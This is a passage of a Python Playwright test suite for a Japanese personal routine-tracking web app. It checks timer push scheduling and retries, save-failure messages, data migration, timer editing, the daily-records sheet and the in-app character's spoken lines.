        self.assertTrue(page.evaluate("document.body.classList.contains('from-notification')"))
        self.assertTrue(page.url.endswith("index.html?mode=standalone#timer"), page.url)
        page.reload()
        page.wait_for_function("dialogue !== null")
        self.assertFalse(page.evaluate("document.body.classList.contains('from-notification')"))
        self.assertNotEqual(page.text_content("#bubble-text"), "そろそろ飯の時間、過ぎてるぞ。食べたら開いて押しておけ。")

    def test_timer_retries_cancel_that_did_not_reach_server(self):
        calls, offline = [], {"cancel": True}
        handler = self.worker_handler(calls, lambda path, m: None if path == "cancel" and offline["cancel"] else (200, {"ok": True, "subscribed": True}))
        page = self.routed_timer_page(calls, handler=handler)
        page.click("#timer-list li[data-id=work] .task-main")
        page.wait_for_selector("#timer-when.is-ok", timeout=3_000)
        self.quit_timer(page)
        page.wait_for_function("JSON.parse(localStorage.getItem('db.timer')).cancelPending === true", timeout=3_000)
        offline["cancel"] = False
        page.reload()  # 開き直したときにやり直す
        page.wait_for_function("JSON.parse(localStorage.getItem('db.timer')).cancelPending === false", timeout=3_000)
        self.assertEqual([c for c in calls if c != "status"], ["schedule", "cancel", "cancel"])

    def test_timer_pending_cancel_does_not_cancel_new_timer(self):
        calls, offline = [], {"cancel": True}
        handler = self.worker_handler(calls, lambda path, m: None if path == "cancel" and offline["cancel"] else (200, {"ok": True, "subscribed": True}))
        page = self.routed_timer_page(calls, handler=handler)
        page.click("#timer-list li[data-id=work] .task-main")
        page.wait_for_selector("#timer-when.is-ok", timeout=3_000)
        self.quit_timer(page)
        page.wait_for_function("JSON.parse(localStorage.getItem('db.timer')).cancelPending === true", timeout=3_000)
        offline["cancel"] = False
        page.click("#timer-list li[data-id=break] .task-main")
        page.wait_for_selector("#timer-when.is-ok", timeout=3_000)
        self.hide_and_return(page, 1000)
        page.wait_for_timeout(300)
        self.assertEqual([c for c in calls if c != "status"], ["schedule", "cancel", "schedule"])  # 新しいタイマーの予約は取り消さない

    def test_timer_resubscribes_when_server_lost_subscription(self):
        calls = []
        def respond(path, method):
            if path == "vapid-public-key":
                return (200, {"publicKey": "BHwerwZnkkro38y8e_YA6eiURgYes1c4BxSzHrU8kWsGJcOF7AvYnH2mievzMzSHhWWTG2DdGjnPDcDXpwrbsYM"})
            if path == "status":
                return (200, {"subscribed": True, "queue": []})
            return (200, {"ok": True, "subscribed": path != "schedule"})
        page = self.routed_timer_page(calls, handler=self.worker_handler(calls, respond), fake_push=True)
        page.click("#timer-list li[data-id=work] .task-main")
        page.wait_for_selector("#timer-when.is-ok", timeout=5_000)
        self.assertEqual([c for c in calls if c != "status"], ["schedule", "vapid-public-key", "subscribe"])

    def test_app_resubscribes_on_open_when_server_lost_subscription(self):
        calls = []
        def respond(path, method):
            if path == "vapid-public-key":
                return (200, {"publicKey": "BHwerwZnkkro38y8e_YA6eiURgYes1c4BxSzHrU8kWsGJcOF7AvYnH2mievzMzSHhWWTG2DdGjnPDcDXpwrbsYM"})
            return (200, {"ok": True, "subscribed": False, "queue": []})
        page = self.routed_timer_page(calls, handler=self.worker_handler(calls, respond), fake_push=True)
        page.wait_for_function("document.getElementById('push-status').textContent.includes('登録し直しました')", timeout=10_000)
        self.assertEqual(calls, ["status", "vapid-public-key", "subscribe"])

    def test_save_failure_is_shown_not_silent(self):
        broken = "() => { Storage.prototype.setItem = function () { throw new DOMException('quota', 'QuotaExceededError'); }; }"
        page = self.tasks_page()
        page.evaluate(broken)
        page.click(ADD_NONE)
        page.fill("#task-title", "保存できないタスク")
        page.click("#task-submit")
        self.assertIn("保存できませんでした", page.text_content("#task-form-status"))
        self.assertTrue(page.is_visible("#task-form"))  # 入力は残す
        self.assertEqual(page.input_value("#task-title"), "保存できないタスク")
        page = self.timer_page()
        page.evaluate(broken)
        page.click("#timer-list li[data-id=work] .task-main")
        self.assertTrue(page.is_visible("#timer-toast"))
        self.assertIn("保存できませんでした", page.text_content("#timer-toast"))
        self.assertTrue(page.is_visible("#timer-idle"))  # 始まっていない
        page = self.clock_page(8, 0)
        page.evaluate(broken)
        page.click(".act[data-record=wake]")
        self.assertIn("保存できませんでした", page.text_content("#toast"))
        self.assertNotIn("done", page.get_attribute(".act[data-record=wake]", "class"))

    # ---------- 機能画面の一言・小さな反応・開始の印（D-039 ⑧） ----------
    def visible_says(self, page, view):
        return page.evaluate("""(v) => [...document.querySelectorAll('#view-' + v + ' .dialogue')]
          .filter((e) => e.getClientRects().length).map((e) => e.querySelector('.line').textContent)""", view)

    def test_timer_say_by_state_and_one_per_screen(self):
        page = self.timer_page()
        self.assertEqual(self.visible_says(page, "timer"), ["時間を区切るなら、ここで計れ。"])
        page.click("#timer-list li[data-id=brush] .task-main")
        page.wait_for_function("['始めたな。3分たったら知らせる。', '時間はこっちで見ておく。'].includes(document.getElementById('timer-say-line').textContent)", timeout=3_000)  # 始めたときの反応（D-059）
        self.assertEqual(len(self.visible_says(page, "timer")), 1)
        page.clock.run_for(3 * 60_000 + 500)  # 終了：終了のセリフだけ（一言は1画面に1つ。C10-02）
        self.assertEqual(self.visible_says(page, "timer"), ["時間だ。口をゆすげ。"])

    def test_timer_rows_show_start_mark_not_read_aloud(self):
        page = self.timer_page()
        marks = page.eval_on_selector_all("#timer-list .timer-go", "els => els.map(e => [e.querySelectorAll('svg').length, e.getAttribute('aria-hidden')])")
        self.assertEqual(marks, [[1, "true"]] * 4)
        self.assertEqual(page.get_attribute("#timer-list li[data-id=work] .task-main", "aria-label"), "「作業」25分を開始")
        self.assertNotEqual(page.evaluate("getComputedStyle(document.querySelector('.timer-go')).color"), "rgb(232, 196, 92)")  # 金は使わない

    def test_schedule_say_counts_only_calendar_events(self):
        # 毎日の生活の時刻（起床・就寝など）は予定に数えない（D-041）。11/9 は予定がない日、11/12 は 18:00 に予定
        events = [{"id": "e1", "title": "打ち合わせ", "allDay": False, "date": "2026-11-12", "start": "18:00", "end": "19:00"}]
        page = self.schedule_page(hour=12, minute=0, day=9, events=events)
        self.assertEqual(self.visible_says(page, "schedule"), ["今日は何も入っていない。先の分だけ見ておけ。"])
        page = self.schedule_page(hour=12, minute=0, day=12, events=events)
        self.assertEqual(self.visible_says(page, "schedule"), ["今日の分はまだ残っている。時間だけ見ておけ。"])
        page.click("#schedule-mode-month")  # 月表示でも同じ一言が1つ
        self.assertEqual(self.visible_says(page, "schedule"), ["今日の分はまだ残っている。時間だけ見ておけ。"])
        page = self.schedule_page(hour=19, minute=30, day=12, events=events)  # 就寝（23:30）は残っているが、予定は過ぎた
        self.assertEqual(self.visible_says(page, "schedule"), ["今日の分はもう過ぎた。先の分を見ておけ。"])

    def test_launch_height_gap_is_compensated_on_iphone_home_screen_app(self):
        # 開いた直後に高さが 59px 短く伝わる状況を模す（D-041）。足りない分だけタブバーを下げ、高さが直ったら戻す
        init = """Object.defineProperty(Navigator.prototype, 'standalone', { get: () => true });
          Object.defineProperty(Screen.prototype, 'height', { get: () => window.__screenH || window.innerHeight + 59 });
          Object.defineProperty(Screen.prototype, 'width', { get: () => window.innerWidth });"""
        page = self.clock_page(8, 0, init_script=init)
        bar = "(() => { const r = document.querySelector('.tabbar').getBoundingClientRect(); return Math.round(r.bottom - window.innerHeight); })()"
        self.assertEqual(page.evaluate("getComputedStyle(document.documentElement).getPropertyValue('--vh-fix')"), "59px")
        self.assertEqual(page.evaluate(bar), 59)  # 伝わっている下端より 59px 下＝実際の画面の下端
        home = page.evaluate("Math.round(document.getElementById('view-home').getBoundingClientRect().bottom - document.querySelector('.tabbar').getBoundingClientRect().top)")
        self.assertLess(home, 0)  # ホームの中身はタブバーに重ならない
        self.assertIn("差 59", page.text_content("#viewport-height"))
        page.evaluate("window.__screenH = window.innerHeight; window.dispatchEvent(new Event('resize'))")  # 高さが正しく伝わった
        self.assertEqual(page.evaluate(bar), 0)

    def test_launch_height_fix_is_off_elsewhere(self):
        page = self.clock_page(8, 0, init_script="Object.defineProperty(Screen.prototype, 'height', { get: () => window.innerHeight + 59 });")
        self.assertEqual(page.evaluate("getComputedStyle(document.documentElement).getPropertyValue('--vh-fix').trim()"), "0px")

    def test_report_say_not_yet_saved_and_reply(self):
        page = self.report_page()
        self.assertEqual(self.visible_says(page, "report"), ["今日の分はまだだ。書けるときに書いておけ。"])
        page.fill("#report-log", "書いた")
        page.click("#report-save")
        page.wait_for_selector("#report-reply", state="visible", timeout=3_000)
        self.assertEqual(self.visible_says(page, "report"), ["記録した。今日の分はこれで終わりだ。"])  # 保存の直後は返事だけ
        page.reload()
        page.wait_for_function("dialogue !== null")
        page.wait_for_function("document.getElementById('report-say-line').textContent !== '…'", timeout=3_000)
        self.assertEqual(self.visible_says(page, "report"), ["今日の分は受け取った。直すなら書き換えろ。"])

    NOT_YET, FILED = "今日の分はまだだ。書けるときに書いておけ。", "今日の分は受け取った。直すなら書き換えろ。"

    def report_say_is(self, page, text):
        page.wait_for_function("(t) => document.getElementById('report-say-line').textContent === t", arg=text, timeout=3_000)

    def test_answered_mood_or_done_task_is_not_a_filed_report(self):
        """記入完了（D-228）：仕事終わりに調子を答えたり、タスクを完了しただけでは「まだ」のまま。日報の画面で入れて「更新する」を押したら完了"""
        for put in ("Report.setMoodFor('good', new Date())", "Report.addDone('資料を送る', new Date())"):
            with self.subTest(put=put):
                page = self.report_page()
                self.report_say_is(page, self.NOT_YET)
                self.assertTrue(page.evaluate(put))  # 日報を開いたまま入ったとき
                self.assertEqual([page.text_content("#report-save"), page.text_content("#report-status")], ["更新する", ""])
                page.reload()
                page.wait_for_function("dialogue !== null")
                self.report_say_is(page, self.NOT_YET)
                self.assertEqual([page.text_content("#report-save"), page.text_content("#report-status")], ["更新する", ""])
                if "addDone" in put:  # タスクだけでは、押しても完了にならない（4つの欄のどれかが要る）
                    page.click("#report-save")
                    self.assertIn("1つの欄", page.text_content("#report-status"))
                    self.assertNotIn("formAt", json.loads(page.evaluate("localStorage.getItem('db.reports')"))["2026-11-09"])
                    page.fill("#report-memo", "請求書を確認する")
                page.click("#report-save")
                page.wait_for_selector("#report-reply", state="visible", timeout=3_000)
                page.reload()
                page.wait_for_function("dialogue !== null")
                self.report_say_is(page, self.FILED)
                self.assertEqual(page.text_content("#report-status"), "保存済み（21:00）")
                self.assertTrue(page.evaluate("Report.addDone('あとから終えた', new Date())"))  # 完了のあとにタスクが入っても、完了のまま
                page.reload()
                page.wait_for_function("dialogue !== null")
                self.report_say_is(page, self.FILED)

    def test_any_one_field_makes_a_filed_report(self):
        """調子・記録・明日へのメモの、どれか1つだけでも記入完了（D-228・D-244）"""
        for field in ("mood", "log", "memo"):
            with self.subTest(field=field):
                page = self.report_page()
                page.click("#report-form .mood[data-mood=normal]") if field == "mood" else page.fill(f"#report-{field}", "ひとこと")
                page.click("#report-save")
                page.wait_for_selector("#report-reply", state="visible", timeout=3_000)
                page.reload()
                page.wait_for_function("dialogue !== null")
                self.report_say_is(page, self.FILED)

    def test_task_check_reaction_only_when_completing(self):
        tasks = [{"id": "a", "title": "やる", "due": None, "done": False, "createdAt": 1},
                 {"id": "b", "title": "済み", "due": None, "done": True, "doneAt": int(datetime(2026, 11, 9, 9, 0).timestamp() * 1000), "createdAt": 2}]
        page = self.tasks_page(tasks=tasks)
        self.assertEqual(page.query_selector_all(".check-enter"), [])  # 開いたときは動かさない
        page.click("#task-list li[data-id=a] .task-done-btn")
        # 押した行のチェックの印が入り（180ms）、そのあと完了の一覧へ移る
        self.assertEqual(page.evaluate("""() => { const b = document.querySelector('#task-list li[data-id=a] .task-check');
          return [b.textContent, b.classList.contains('check-enter'), getComputedStyle(b).animationDuration]; }"""), ["✓", True, "0.18s"])
        self.assertTrue(json.loads(page.evaluate("localStorage.getItem('db.tasks')"))[0]["done"])  # 保存はすぐ
        page.wait_for_selector("#done-list li[data-id=a]", state="attached", timeout=3_000)
        self.assertEqual(page.query_selector_all("#task-list li[data-id=a]"), [])
        self.assertEqual(page.query_selector_all(".check-enter"), [])  # 移ったあとは動きの印が残らない
        page.click("#done-section summary")
        page.click("#done-list li[data-id=b] .task-done-btn")  # 未完了に戻すときは動かさず、すぐ移る
        self.assertEqual(len(page.query_selector_all("#task-list li[data-id=b]")), 1)
        self.assertEqual(page.query_selector_all(".check-enter"), [])

    def test_task_check_reaction_skipped_with_reduced_motion(self):
        tasks = [{"id": "a", "title": "やる", "due": None, "done": False, "createdAt": 1}]
        page = self.tasks_page(tasks=tasks)
        page.emulate_media(reduced_motion="reduce")
        page.click("#task-list li[data-id=a] .task-done-btn")
        self.assertEqual(page.query_selector_all("#task-list li[data-id=a]"), [])  # 待たずに移る
        self.assertEqual(page.query_selector_all(".check-enter"), [])

    # ---------- 保存の形の引き継ぎ（D-043） ----------
    def test_phase1_data_is_carried_over_to_new_layout(self):
        old = {
            "tasks.v1": [{"id": "a", "title": "前からのタスク", "due": "2026-11-09", "done": False, "doneAt": None, "createdAt": 5}],
            "reports.v1": {"2026-11-08": {"mood": "good", "done": "前の日報", "savedAt": 1}},
            "reports.draft": {"date": "2026-11-09", "mood": None, "done": "書きかけ", "left": "", "tomorrow": ""},
            "timer.v1": {"custom": [{"id": "x", "name": "読書", "minutes": 15}], "running": None, "done": None},
            "records.today": {"date": "2026-11-09", "items": {"wake": "07:12"}},
        }
        init = "if (!localStorage.getItem('db.meta')) { %s }" % " ".join(
            "localStorage.setItem(%s, %s);" % (json.dumps(k), json.dumps(json.dumps(v))) for k, v in old.items())
        page = self.clock_page(10, 0, init_script=init)
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.meta')"))["schema"], 7)
        for key in old:
            self.assertIsNone(page.evaluate("localStorage.getItem(%s)" % json.dumps(key)), key)  # 古い場所は片づける
        self.assertEqual(page.evaluate("Records.day().wake.time"), "07:12")
        tasks = json.loads(page.evaluate("localStorage.getItem('db.tasks')"))
        self.assertEqual([tasks[0]["title"], tasks[0]["updatedAt"]], ["前からのタスク", 5])
        page.goto(self.base + "index.html?mode=standalone#tasks")
        page.wait_for_function("dialogue !== null")
        self.assertEqual(self.open_titles(page), ["前からのタスク"])
        page.evaluate("location.hash = '#report'")
        self.assertEqual(page.input_value("#report-log"), "書きかけ")
        self.assertIn("前の日報", page.text_content("#report-list"))
        page.evaluate("location.hash = '#timer'")
        self.assertIn("読書", page.text_content("#timer-list"))

    def test_report_fields_carried_over_to_d149(self):
        """日報の欄の改定（D-149。版 2 → 3）：できたこと → 今日の記録、明日いちばんにやること → 明日へのメモ。やり残したことは古い名前のまま残し、
        これまでの日報に「やり残したこと」として出す。書きかけも移す。前の版でタスクを足した「・名前」の行は、未完了に戻すと今までどおり外す"""
        reports = {"2026-11-08": {"mood": "good", "done": "資料\n・見積もり", "left": "請求書", "tomorrow": "確認", "savedAt": 1}}
        draft = {"date": "2026-11-09", "mood": "tired", "done": "書きかけ", "left": "", "tomorrow": "朝いち"}
        tasks = [{"id": "a", "title": "見積もり", "due": None, "done": True, "doneAt": int(datetime(2026, 11, 8, 15).timestamp() * 1000), "createdAt": 1, "toReport": True}]
        init = ("localStorage.setItem('db.meta', JSON.stringify({ schema: 2 }));"
                "localStorage.setItem('db.reports', %s); localStorage.setItem('db.reportDraft', %s); localStorage.setItem('db.tasks', %s);"
                % tuple(json.dumps(json.dumps(x)) for x in (reports, draft, tasks)))
        page = self.clock_page(10, 0, "#report", init_script=init)
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.meta')"))["schema"], 7)
        r = json.loads(page.evaluate("localStorage.getItem('db.reports')"))["2026-11-08"]
        self.assertEqual(r, {"mood": "good", "log": "資料\n・見積もり", "left": "請求書", "memo": "確認", "savedAt": 1})
        self.assertEqual((page.input_value("#report-log"), page.input_value("#report-memo")), ("書きかけ", "朝いち"))
        page.click("#report-list li:first-child summary")
        dl = page.text_content("#report-list li:first-child dl")
        for word in ("できごと", "やり残したこと", "請求書", "明日へのメモ", "確認"):
            self.assertIn(word, dl)
        page.evaluate("location.hash = '#tasks'")
        page.click("#done-section summary")
        page.click("#done-list .task-done-btn")  # 前の版で入れた行も、未完了に戻すと外す
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.reports')"))["2026-11-08"]["log"], "資料")

    def test_migration_does_not_overwrite_new_data_or_run_twice(self):
        init = """localStorage.setItem('db.meta', JSON.stringify({ schema: 2 }));
          localStorage.setItem('db.tasks', JSON.stringify([{ id: 'n', title: '新しいほう', done: false, createdAt: 1 }]));
          localStorage.setItem('tasks.v1', JSON.stringify([{ id: 'o', title: '古いほう', done: false, createdAt: 1 }]));"""
        page = self.clock_page(10, 0, "#tasks", init_script=init)
        self.assertEqual(self.open_titles(page), ["新しいほう"])

    def test_tasks_get_updated_at_for_sync(self):
        page = self.tasks_page()
        page.click(ADD_NONE)
        page.fill("#task-title", "同期の印")
        page.click("#task-submit")
        t = json.loads(page.evaluate("localStorage.getItem('db.tasks')"))[0]
        self.assertEqual(t["updatedAt"], t["createdAt"])
        page.clock.fast_forward(60_000)
        page.click("#task-list .task-done-btn")
        t2 = json.loads(page.evaluate("localStorage.getItem('db.tasks')"))[0]
        self.assertGreater(t2["updatedAt"], t["updatedAt"])

    # ---------- タイマーの時間を変える（D-044） ----------
    def test_timer_first_timer_editable_and_one_touch_start_kept(self):
        page = self.timer_page()
        # 鉛筆を押すと編集の画面。初めから入っているものも、名前も時間も変えられる（D-206）
        page.click("#timer-list li[data-id=work] .timer-edit")
        self.assertTrue(page.is_visible("#timer-form"))
        self.assertEqual(page.text_content("#timer-form-title"), "タイマーを編集")
        self.assertEqual([page.input_value("#timer-new-name"), page.input_value("#timer-new-min")], ["作業", "25"])
        self.assertTrue(page.is_hidden("#timer-new-reset"))
        self.assertTrue(page.is_hidden("#timer-keep-row"))  # 保存するかどうかは、新しく作るときだけ
        self.assertTrue(page.is_visible("#timer-delete"))
        self.assertTrue(page.is_hidden("#timer-running"))  # 編集を押しただけでは始まらない
        self.assertEqual(page.evaluate(self.GOLD_FILLS), ["timer-new-save"])  # 金の塗りは「保存」だけ
        page.fill("#timer-new-min", "0")
        page.click("#timer-new-save")
        self.assertTrue(page.is_visible("#timer-form"))  # 範囲外は保存しない
        page.fill("#timer-new-min", "50")
        page.click("#timer-new-save")
        self.assertTrue(page.is_hidden("#timer-form"))
        self.assertEqual(page.text_content("#timer-list li[data-id=work]"), "作業50分")
        self.assertEqual(self.timer_state(page)["list"][0], {"id": "work", "name": "作業", "minutes": 50})
        page.reload()  # 変えた時間は残る
        page.wait_for_function("dialogue !== null")
        self.assertEqual(page.text_content("#timer-list li[data-id=work] .timer-min"), "50分")
        self.assertEqual(page.get_attribute("#timer-list li[data-id=work] .task-main", "aria-label"), "「作業」50分を開始")
        # ワンタッチで開始（▶でも名前でも時間でも）。変えた時間で始まる
        for part in (".timer-go", ".task-title", ".timer-min"):
            page.click("#timer-list li[data-id=work] " + part)
            self.assertEqual([page.text_content("#timer-name"), page.text_content("#timer-rest")], ["作業", "50:00"], part)
            self.quit_timer(page)
        # 初めの時間に戻す
        page.click("#timer-list li[data-id=work] .timer-edit")
        self.assertEqual(page.text_content("#timer-new-reset"), "最初の時間（25分）に戻す")
        page.click("#timer-new-reset")
        self.assertEqual(page.text_content("#timer-list li[data-id=work] .timer-min"), "25分")
        # 名前を変えたら、終わったときのセリフも名前に合わせる
        page.click("#timer-list li[data-id=brush] .timer-edit")
        page.fill("#timer-new-name", "体操")
        page.click("#timer-new-save")
        page.click("#timer-list li[data-id=brush] .task-main")
        self.assertEqual([page.text_content("#timer-name"), self.timer_state(page)["running"]["kind"]], ["体操", "default"])

    def test_timer_added_one_can_be_edited(self):
        state = {"custom": [{"id": "x", "name": "読書", "minutes": 15}], "running": None, "done": None}  # 前の形のまま（移していないとき）も読める
        page = self.timer_page(state=state, size=(375, 667))
        page.click("#timer-list li[data-id=x] .timer-edit")
        self.assertEqual([page.input_value("#timer-new-name"), page.input_value("#timer-new-min")], ["読書", "15"])
        page.fill("#timer-new-name", "長い読書")
        page.fill("#timer-new-min", "40")
        page.click("#timer-new-save")
        self.assertEqual(self.timer_state(page)["list"][-1], {"id": "x", "name": "長い読書", "minutes": 40})
        self.assertEqual(page.text_content("#timer-list li[data-id=x]"), "長い読書40分")
        # 「＋ 新しいタイマー」は空の画面で開く（変える途中の内容が残らない）
        page.click("#timer-new-open")
        self.assertEqual([page.text_content("#timer-form-title"), page.input_value("#timer-new-name"), page.input_value("#timer-new-min")], ["新しいタイマー", "", ""])
        self.assertTrue(page.is_visible("#timer-keep-row"))
        page.mouse.click(180, 20)  # 枠の外を押すと閉じる
        self.assertTrue(page.is_hidden("#timer-form"))

    # ---------- 記録の種類を増やす（D-046） ----------
    def docked(self, page):
        return page.eval_on_selector_all(".act", "els => els.map(e => e.dataset.record)")

    def test_dock_shows_kinds_for_time_of_day(self):
        cases = [((7, 12), ["wake", "breakfast", "work_start"], "wake"), ((12, 30), ["work_start", "lunch", "break"], "work_start"),
                 ((18, 0), ["break", "work_end", "dinner"], "work_end"), ((21, 30), ["work_end", "dinner", "bath"], "work_end"),
                 ((1, 0), ["bath", "brush", "sleep"], "bath")]
        for (h, m), kinds, primary in cases:
            with self.subTest(hour=h):
                page = self.clock_page(h, m, day=10)
                self.assertEqual(self.docked(page), kinds)
                self.assertEqual(self.primaries(page), [primary])
                self.assertEqual(len(page.query_selector_all("#records-more")), 1)

    def test_dock_prefers_unrecorded_and_moves_on(self):
        page = self.clock_page(10, 30)
        self.assertEqual(self.docked(page), ["wake", "breakfast", "work_start"])  # 4つ当てはまる時間帯：一日の順で3つ
        page.click(".act[data-record=wake]")
        page.click("#toast .undo")
        page.click(".act[data-record=wake]")
        self.assertEqual(self.docked(page), ["breakfast", "work_start", "break"])  # 記録したものは、未記録のものに譲る
        self.assertEqual(page.evaluate("Records.day().wake.time"), "10:30")

    def test_break_can_be_recorded_many_times_and_is_never_primary(self):
        page = self.clock_page(14, 0)
        self.assertNotIn("break", self.primaries(page))
        page.click(".act[data-record=break]")
        self.assertEqual(page.text_content("#bubble-text"), "少し休め。戻る時間は自分で決めろ。")
        page.clock.fast_forward(30 * 60_000)
        page.click(".act[data-record=break]")
        self.assertIn("2回目", page.text_content("#toast"))
        self.assertEqual(page.text_content(".act[data-record=break]"), "休憩 2回・14:30")
        self.assertNotIn("done", page.get_attribute(".act[data-record=break]", "class"))
        page.click("#toast .undo")  # 取り消しは最後の1回だけ
        self.assertEqual(page.evaluate("Records.day().break.map((b) => b.time)"), ["14:00"])

    def test_records_sheet_record_undo_and_skip(self):
        page = self.clock_page(8, 0)
        page.click("#records-more")
        self.assertTrue(page.is_visible("#records-sheet"))
        self.assertEqual(page.text_content("#records-sheet-title"), "11月9日(月)の記録")
        rows = page.eval_on_selector_all("#records-list .sheet-row", "els => els.map(e => e.dataset.record)")
        self.assertEqual(rows, ["wake", "breakfast", "work_start", "lunch", "break", "work_end", "dinner", "bath", "brush", "sleep"])
        row = "#records-list .sheet-row[data-record=%s]"
        # 時間帯の外のもの（入浴）を記録する → 一言が出て、状態が変わる
        page.click(row % "bath" + " button:text-is('記録')")
        self.assertIn("✓ 08:00", page.text_content(row % "bath"))
        page.click(row % "bath" + " button:text-is('取り消す')")
        self.assertIn("未記録", page.text_content(row % "bath"))
        # 今日はなし：ホームに出なくなる
        page.click(row % "breakfast" + " button:text-is('今日はなし')")
        self.assertIn("今日はなし", page.text_content(row % "breakfast" + " .sheet-state"))
        self.assertEqual(page.evaluate("Records.day().breakfast.skipped"), True)
        page.click("#records-sheet-close")
        self.assertFalse(page.is_visible("#records-sheet"))
        self.assertEqual(self.docked(page), ["wake", "work_start"])
        page.click("#records-more")
        page.click(row % "breakfast" + " button:text-is('なしをやめる')")
        page.click("#records-sheet-close")
        self.assertEqual(self.docked(page), ["wake", "breakfast", "work_start"])
        self.assertEqual(page.text_content("#bubble-text"), "今日は早めに済ませたんだな。")  # 一覧から記録してもセリフで応える（8時は入浴の予定より1時間以上早い。D-162）

    def test_records_sheet_fits_and_touch_sizes(self):
        page = self.clock_page(8, 0, size=(375, 667), safe=(20, 0))
        page.click("#records-more")
        self.assertLessEqual(page.evaluate("document.getElementById('records-sheet').scrollWidth"), 375)
        sizes = page.eval_on_selector_all("#records-sheet button", "els => els.map(e => [e.textContent, Math.round(e.getBoundingClientRect().height), Math.round(e.getBoundingClientRect().width)])")
        self.assertTrue(all(h >= 44 and w >= 44 for _, h, w in sizes), sizes)
        fills = page.evaluate("""() => [...document.querySelectorAll('#records-sheet *')]
          .filter((e) => e.getClientRects().length && getComputedStyle(e).backgroundColor === 'rgb(232, 196, 92)').length""")
        self.assertEqual(fills, 0)  # 一覧には金の塗りを使わない

    def test_records_sheet_manual_time_once_per_day(self):
        """「…」の一覧の鉛筆で、各項目の時刻を手で入れられる。1項目につき1日1回、先の時刻は入れない。キィニチは何も言わない（D-079）"""
        def ms(h, m):
            return int(datetime(2026, 11, 9, h, m).timestamp() * 1000)
        records = {"2026-11-09": {"wake": {"time": "07:05", "at": ms(7, 5)}, "break": [{"time": "15:00", "at": ms(15, 0)}]}}
        init = "localStorage.setItem('db.records', %s);" % json.dumps(json.dumps(records)) + MOOD_NORMAL
        page = self.clock_page(20, 30, init_script=init, size=(375, 667), safe=(20, 0))
        bubble = page.text_content("#bubble-text")
        page.click("#records-more")
        row = "#records-list .sheet-row[data-record=%s]"
        self.assertEqual(page.get_attribute("#records-sheet-edit", "aria-label"), "時刻を手で入れる")
        self.assertEqual(page.get_attribute("#records-sheet-edit", "aria-pressed"), "false")
        self.assertEqual(page.query_selector_all("#records-list input"), [])  # ふだんは今までどおりのボタン
        page.click("#records-sheet-edit")
        self.assertEqual(page.get_attribute("#records-sheet-edit", "aria-pressed"), "true")
        self.assertTrue(page.is_visible("#records-sheet-note"))
        self.assertEqual(len(page.query_selector_all("#records-list input[type=time]")), 10)
        self.assertEqual(page.input_value(row % "wake" + " input"), "07:05")  # 記録があればその時刻
        self.assertEqual(page.input_value(row % "dinner" + " input"), "19:30")  # なければ過ぎた予定の時刻
        self.assertEqual(page.input_value(row % "bath" + " input"), "20:30")  # 予定がまだ先なら今
        self.assertLessEqual(page.evaluate("document.getElementById('records-sheet').scrollWidth"), 375)
        # 夕食を 19:10 で入れる
        page.fill(row % "dinner" + " input", "19:10")
        page.click(row % "dinner" + " button:text-is('入れる')")
        self.assertEqual(page.text_content("#records-sheet-status"), "「夕食」を 19:10 で入れました")
        self.assertEqual(page.text_content(row % "dinner" + " .sheet-state"), "✓ 19:10（手入力）")
        self.assertEqual(page.text_content(row % "dinner" + " .sheet-acts"), "今日は入力済み")  # 1日1回
        self.assertEqual(page.evaluate("Records.day().dinner"), {"time": "19:10", "at": ms(19, 10), "manual": True})
        # 記録済みの起床を直す（入れ替え）
        page.fill(row % "wake" + " input", "06:50")
        page.click(row % "wake" + " button:text-is('入れる')")
        self.assertEqual(page.evaluate("Records.day().wake"), {"time": "06:50", "at": ms(6, 50), "manual": True})
        # 先の時刻・深夜（次の暦日）の先の時刻は入れない
        for t in ("21:00", "01:30"):
            page.fill(row % "bath" + " input", t)
            page.click(row % "bath" + " button:text-is('入れる')")
            self.assertEqual(page.text_content("#records-sheet-status"), "これから先の時刻は入れられません")
        self.assertIsNone(page.evaluate("Records.day().bath || null"))
        # 休憩は1回足して時刻の順に並べる
        page.fill(row % "break" + " input", "13:00")
        page.click(row % "break" + " button:text-is('入れる')")
        self.assertEqual([r["time"] for r in page.evaluate("Records.day().break")], ["13:00", "15:00"])
        self.assertEqual(page.text_content(row % "break" + " .sheet-state"), "✓ 2回・最後 15:00（手入力）")
        self.assertEqual(page.text_content(row % "break" + " .sheet-acts"), "今日は入力済み")
        # 鉛筆をもう一度押すと、いつものボタンに戻る。手で入れた印は残る
        page.click("#records-sheet-edit")
        self.assertEqual(page.query_selector_all("#records-list input"), [])
        self.assertTrue(page.is_visible(row % "dinner" + " button:text-is('取り消す')"))
        self.assertEqual(page.text_content(row % "dinner" + " .sheet-state"), "✓ 19:10（手入力）")
        page.click("#records-sheet-close")
        self.assertEqual(page.text_content("#bubble-text"), bubble)  # キィニチは何も言わない
        # スプレッドシートには「記録（手入力）」で送る
        sent = page.evaluate("Sync.payload().records['2026-11-09']")
        self.assertIn({"kind": "dinner", "label": "夕食", "time": "19:10", "n": 1, "state": "記録（手入力）", "at": "2026-11-09 19:10"}, sent)
        # 開き直すと、いつものボタンの形から
        page.click("#records-more")
        self.assertEqual(page.get_attribute("#records-sheet-edit", "aria-pressed"), "false")
        self.assertEqual(page.query_selector_all("#records-list input"), [])

    def test_dock_labels_fit_with_three_buttons(self):
        for (h, m) in ((18, 0), (21, 30), (9, 3)):
            page = self.clock_page(h, m, size=(375, 667), safe=(20, 0))
            for kind in self.docked(page):
                page.click(".act[data-record=%s]" % kind)
            over = page.eval_on_selector_all(".act, #records-more", "els => els.filter(e => e.scrollWidth > e.clientWidth).map(e => e.textContent)")
            self.assertEqual(over, [], (h, m))

    # ---------- キィニチの一言のオン・オフ（D-047） ----------
    def test_screen_lines_can_be_turned_off(self):
        page = self.timer_page()
        self.assertEqual(len(self.visible_says(page, "timer")), 1)
        page.evaluate("location.hash = '#set-kiinichi'")
        self.assertEqual([page.get_attribute("#pref-lines", "aria-checked"), page.text_content("#pref-lines")], ["true", "オン"])
        page.click("#pref-lines")
        self.assertEqual([page.get_attribute("#pref-lines", "aria-checked"), page.text_content("#pref-lines")], ["false", "オフ"])
        page.reload()  # 覚えている
        page.wait_for_function("dialogue !== null")
        self.assertEqual(page.get_attribute("#pref-lines", "aria-checked"), "false")
        for view in ("timer", "tasks", "schedule", "report"):
            page.evaluate("v => location.hash = '#' + v", view)
            self.assertEqual(self.visible_says(page, view), [], view)
        page.evaluate("location.hash = '#report'")
        page.fill("#report-log", "書いた")
        page.click("#report-save")
        page.wait_for_timeout(300)
